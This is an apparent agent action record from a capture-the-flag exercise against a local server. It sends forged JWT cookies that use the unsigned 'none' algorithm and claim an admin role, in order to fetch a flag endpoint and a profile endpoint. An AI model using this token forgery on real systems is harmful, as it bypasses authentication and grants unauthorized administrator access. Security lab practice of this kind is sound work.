# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"cookie_wrapped_none","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"reason":"无尾点号 token（两段）访问 /gettheflag 观察明文","tool_name":"do_http_request"},{"identifier":"profile_hex_role","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/profile?format=json"},"reason":"带 format=json 访问 /profile","tool_name":"do_http_request"},{"identifier":"gettheflag_exact_accept","params":{"headers":{"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"reason":"模拟浏览器 Accept 头访问 /gettheflag","tool_name":"do_http_request"}],"identifier":"flag_cookie_shape_probe"}
```

